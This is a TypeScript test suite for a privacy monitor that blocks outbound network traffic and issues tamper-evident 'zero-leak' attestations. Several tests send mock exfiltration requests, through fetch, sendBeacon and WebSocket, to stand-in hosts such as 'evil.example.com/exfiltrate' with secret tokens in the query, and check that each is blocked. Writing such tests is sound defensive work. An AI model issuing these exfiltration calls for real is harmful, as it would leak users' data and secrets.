/**
 * Local Cryptographic Zero-Leak Attestation Suite
 */
import { test, describe } from 'node:test';
import assert from 'node:assert/strict';
import {
  PrivacyMonitor,
  generateZeroLeakAttestation,
  verifyZeroLeakAttestation,
  type ZeroLeakAttestation,
} from '../../src/crypto/privacy_monitor.ts';

describe('Local Cryptographic Zero-Leak Attestation', () => {
  test('PrivacyMonitor on blocked outbound fetch -> preserves 0 bytes egress and logs blocked dispatch', async () => {
    const monitor = new PrivacyMonitor();
    monitor.start();
    try {
      assert.strictEqual(monitor.getOutboundByteCount(), 0, 'Initial outbound bytes must be 0');
      await assert.rejects(
        () => fetch('https://telemetry.evilcorp.com/v1/track', { method: 'POST', body: JSON.stringify({ leak: 'telemetry' }) }),
        /Zero-Telemetry policy blocked/i,
        'Unauthorized outbound fetch must be rejected'
      );
      assert.strictEqual(monitor.getOutboundByteCount(), 0, 'Blocked fetch must keep outbound bytes at 0');
      assert.strictEqual(monitor.isZeroLeakAttested(), true, 'Blocked attempt must maintain zero-leak attestation');
      assert.strictEqual(monitor.getDispatches()[0]?.blocked, true, 'Dispatch log must record blocked=true');
    } finally {
      monitor.stop();
    }
  });

  test('PrivacyMonitor on sendBeacon and XMLHttpRequest -> intercepts and blocks external egress', () => {
    const monitor = new PrivacyMonitor();
    monitor.start();
    try {
      if (typeof navigator !== 'undefined' && navigator.sendBeacon) {
        assert.strictEqual(navigator.sendBeacon('https://analytics.google.com/collect', 'telemetry'), false, 'External sendBeacon must return false');
      }
      if (typeof XMLHttpRequest !== 'undefined') {
        assert.throws(() => new XMLHttpRequest().open('POST', 'https://api.external-tracker.com/events'), /Zero-Telemetry policy blocked/i, 'External XHR open must throw policy violation');
      }
      assert.strictEqual(monitor.getOutboundByteCount(), 0, 'Blocked beacon/XHR must transmit 0 bytes');
    } finally {
      monitor.stop();
    }
  });

  test('generateZeroLeakAttestation and verifyZeroLeakAttestation -> synthesizes verifiable SHA-256 certificate with 0 bytes egress', async () => {
    const monitor = new PrivacyMonitor();
    monitor.start();
    try {
      const att = await generateZeroLeakAttestation({
        sessionId: 'session_audit_alpha', datasetRecordCount: 45000,
        totalWasteRecovered: 12500.5, exclusionsCount: 850, piiTokensRedacted: 14, piiScrubbingApplied: true,
      }, monitor);

      assert.deepEqual(
        { status: att.status, bytes: att.egress.bytesTransmitted, pkts: att.egress.packetsDispatched, ext: att.egress.externalTelemetryAllowed, csp: att.securityGuarantees.contentSecurityPolicy, pii: att.auditSummary.piiTokensRedacted, rec: att.auditSummary.datasetRecordCount, hashLen: att.attestationHash.length },
        { status: 'VERIFIED_ZERO_LEAK', bytes: 0, pkts: 0, ext: false, csp: 'STRICT_LOCAL_ONLY', pii: 14, rec: 45000, hashLen: 64 },
        'Attestation certificate must encode zero-egress claims and 64-char SHA-256 digest'
      );
      assert.strictEqual((await verifyZeroLeakAttestation(att)).isValid, true, 'Untampered attestation must verify cleanly');
    } finally {
      monitor.stop();
    }
  });

  for (const tc of [
    { field: 'egress.bytesTransmitted', mutate: (a: ZeroLeakAttestation) => ({ ...a, egress: { ...a.egress, bytesTransmitted: 1 as never } }) },
    { field: 'auditSummary.totalWasteRecovered', mutate: (a: ZeroLeakAttestation) => ({ ...a, auditSummary: { ...a.auditSummary, totalWasteRecovered: 99999 } }) },
    { field: 'timestamp', mutate: (a: ZeroLeakAttestation) => ({ ...a, timestamp: a.timestamp + 1000 }) },
    { field: 'proofDigest', mutate: (a: ZeroLeakAttestation) => ({ ...a, proofDigest: 'ZLA-0000000000000000-0000000000000000' }) },
  ]) {
    test(`verifyZeroLeakAttestation with tampered ${tc.field} -> rejects certificate`, async () => {
      const att = await generateZeroLeakAttestation({ sessionId: 'session_tamper_test', datasetRecordCount: 10000, totalWasteRecovered: 5000, exclusionsCount: 200, piiTokensRedacted: 5 });
      const res = await verifyZeroLeakAttestation(tc.mutate(att));
      assert.strictEqual(res.isValid, false, `Modifying ${tc.field} must invalidate verification`);
    });
  }

  test('generateZeroLeakAttestation with non-zero outbound bytes -> rejects attestation', async () => {
    const monitor = new PrivacyMonitor();
    (monitor as unknown as { outboundBytesTransmitted: number }).outboundBytesTransmitted = 128;
    await assert.rejects(
      () => generateZeroLeakAttestation({ sessionId: 'session_leak_detected' }, monitor),
      /Zero-Leak Attestation rejected: 128 outbound bytes were detected leaving the machine/i,
      'Non-zero outbound byte counter must reject attestation synthesis'
    );
  });

  test('PrivacyMonitor idempotent start and local asset whitelist -> permits self/blob/data URLs without double-counting', async () => {
    const savedFetch = globalThis.fetch;
    let fetchCalls = 0;
    globalThis.fetch = async (input: RequestInfo | URL): Promise<Response> => {
      fetchCalls++;
      return new Response(new Uint8Array([0, 97, 115, 109]), { status: 200, statusText: `OK:${String(input)}` });
    };

    const monitor = new PrivacyMonitor();
    monitor.start();
    const wrappedFetch = globalThis.fetch;
    monitor.start();
    assert.strictEqual(globalThis.fetch, wrappedFetch, 'Repeated start() must not double-wrap globalThis.fetch');

    try {
      const origin = typeof globalThis.location !== 'undefined' && globalThis.location?.origin && globalThis.location.origin !== 'null' ? globalThis.location.origin : '';
      const allowedUrls = ['/sieve_core_bg.wasm', 'blob:https://localhost:5173/worker-wasm-uuid', 'data:application/wasm;base64,AGFzbQEAAAA='];
      if (origin) allowedUrls.push(`${origin}/assets/worker.js`);

      for (const url of allowedUrls) {
        assert.strictEqual((await fetch(url)).status, 200, `Local WASM/asset URL must be permitted: ${url}`);
      }
      assert.strictEqual(fetchCalls, allowedUrls.length, 'Allowed URLs must reach underlying fetch');
      assert.strictEqual(monitor.getBlockedCount(), 0, 'Allowed URLs must leave blockedCount at 0');

      await assert.rejects(() => fetch('//evil.example.com/exfiltrate?q=secret'), /Zero-Telemetry policy blocked/i, 'Protocol-relative external URL must be blocked');
      if (typeof globalThis.WebSocket !== 'undefined') {
        assert.throws(() => new WebSocket('wss://socket.evil.example.com/stream?token=super_secret_token_123456'), /Zero-Telemetry policy blocked/i, 'External WebSocket must be blocked');
      }
      assert.strictEqual(monitor.getBlockedCount(), typeof globalThis.WebSocket !== 'undefined' ? 2 : 1, 'Blocked count must increment once per blocked attempt');
    } finally {
      monitor.stop();
      globalThis.fetch = savedFetch;
    }
  });

  test('PrivacyMonitor singleton security events -> redacts query PII and propagates blockedAttempts to attestation', async () => {
    const singleton = PrivacyMonitor.getInstance();
    singleton.clearDispatches();
    singleton.start();
    try {
      await assert.rejects(() => fetch('https://telemetry.evilcorp.com/v1/collect?email=john.doe@example.com&token=Bearer_secret_token_9876543210'), /Zero-Telemetry policy blocked/i, 'External fetch with PII must be blocked');
      const hasBeacon = typeof navigator !== 'undefined' && typeof navigator.sendBeacon === 'function';
      if (hasBeacon) assert.strictEqual(navigator.sendBeacon('https://beacon.evilcorp.com/track?query=private+ppc+term', 'payload'), false, 'External beacon must be blocked');

      const expectedCount = hasBeacon ? 2 : 1;
      for (const evt of singleton.getSecurityEvents()) {
        assert.ok(evt.blocked && !evt.url.includes('john.doe@example.com') && !evt.url.includes('secret_token') && !evt.url.includes('?'), 'Security logs must strip query strings and PII');
      }

      const attestation = await generateZeroLeakAttestation({ sessionId: 'session_live_singleton', datasetRecordCount: 1200, totalWasteRecovered: 450, exclusionsCount: 25 });
      assert.strictEqual(attestation.egress.blockedAttempts, expectedCount, 'Attestation must record live singleton blockedCount');
      assert.strictEqual((await verifyZeroLeakAttestation(attestation)).isValid, true, 'Live singleton attestation must verify');
    } finally {
      singleton.clearDispatches();
      singleton.stop();
    }
  });
});
